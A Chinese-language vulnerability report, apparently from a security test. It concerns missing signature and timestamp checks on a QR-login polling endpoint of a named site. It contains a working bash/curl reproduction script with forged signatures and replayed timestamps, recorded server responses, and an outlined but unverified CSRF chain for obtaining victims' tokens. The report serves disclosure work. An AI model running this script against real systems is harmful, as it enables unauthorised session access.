# 扫码登录 qrResult 签名校验缺失（sign 仅非空 / timestamp 无时效）

## 接口
- GET  /v1/uaa/authorize/token/qr        匿名下发 qrKey + PKCS#8 RSA-1024 私钥（每次新密钥对）
- GET  /v1/uaa/authorize/token/qrResult  参数 qrKey、timestamp(ms)、sign(base64)

## 复现脚本
```bash
#!/usr/bin/env bash
# 用法: TARGET=https://www.bitradex.ai bash qr_result_sign_bypass.sh
TARGET=${TARGET:-https://www.bitradex.ai}
UA=${UA:-"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36"}
WORK=$(mktemp -d); cd "$WORK" || exit 1

# 1) 匿名取 qrKey 与配套私钥
curl -sS "$TARGET/v1/uaa/authorize/token/qr" -H 'Accept: */*' -H "User-Agent: $UA" -o qr.json
python3 - <<'PY' > env.sh
import json
d=json.load(open('qr.json'))['data']
print(f"QR={d['qrKey']}")
open('qr_priv.b64','w').write(d['privateKey'])
PY
. ./env.sh
echo "[*] qrKey=$QR"

# 私钥是 PKCS#8 base64（无 PEM 头），补头尾后 64 列折行由 openssl 直接读 base64 更简单：
openssl rsa -inform DER -in <(base64 -d qr_priv.b64) -out qr_priv.pem -traditional 2>/dev/null \
  || openssl pkey -inform DER -in <(base64 -d qr_priv.b64) -out qr_priv.pem

TS=$(date +%s%3N)
URL="$TARGET/v1/uaa/authorize/token/qrResult"

echo "== A. 正确签名 =="
printf 'timestamp=%s&qrKey=%s' "$TS" "$QR" > msg.txt
SIGN=$(openssl dgst -sha1 -sign qr_priv.pem msg.txt | base64 -w0)
curl -sS "$URL?qrKey=$QR&timestamp=$TS&sign=$SIGN" -H "User-Agent: $UA"; echo

echo "== B. sign=AAAA =="
curl -sS "$URL?qrKey=$QR&timestamp=$TS&sign=AAAA" -H "User-Agent: $UA"; echo

echo "== C. sign=AA== =="
curl -sS "$URL?qrKey=$QR&timestamp=$TS&sign=AA==" -H "User-Agent: $UA"; echo

echo "== D. 无 sign =="
curl -sS "$URL?qrKey=$QR&timestamp=$TS" -H "User-Agent: $UA"; echo

echo "== E. 10 分钟前 timestamp + sign=AAAA =="
OLD=$((TS-600000))
curl -sS "$URL?qrKey=$QR&timestamp=$OLD&sign=AAAA" -H "User-Agent: $UA"; echo
```

## 实测回显（2026-11-10，同一 qrKey）
```
A 正确签名   -> {"code":0,"msg":"Success.","data":null}
B sign=AAAA  -> {"code":0,"msg":"Success.","data":null}
C sign=AA==  -> {"code":0,"msg":"Success.","data":null}
D 无 sign    -> {"code":405,"msg":"sign sign not null;"}
E 旧时间戳   -> {"code":0,"msg":"Success.","data":null}
```
TTL 之外：{"code":921,"msg":"二维码已过期"}（未知 qrKey 同响应）。
约 3.5 分钟后同 qrKey 即转 921，说明会话有效期只由 qrKey 自身 TTL 决定，与 timestamp 无关。

## 交叉验证（换密钥对）
用另一会话（不同 qrKey/私钥）对 A 会话的 qrKey 签名，同样 code 0 —— 服务端未把签名与 qrKey 绑定。

## 前端原文（webpack chunk login-*.js）
```js
n.updateString("timestamp=".concat(e,"&qrKey=").concat(g));
let a = V.hextob64(n.sign()), s = "";
// params: { timestamp, qrKey, sign: a }
```

## 影响与边界
- 服务端下发的私钥本应是"轮询者持有证明"，实际失效 ⇒ 任何取得 qrKey 的一方无需私钥即可轮询。
- qrKey 泄露途径：二维码内容为 `<qrKey>&qrLogin`（可被拍照/截图/屏幕共享/日志/中间人获取）。
- 未闭环部分：本环境无 App 端扫码确认接口与真实账号，未观察到 loginStatus=1 后返回 accessToken 的报文，因此按"签名校验缺失"定级 medium；QR 登录 CSRF 组合链（先自助取 qrKey 诱导受害者扫"攻击者二维码"→ 攻击者轮询换 token）待有账号时验证。
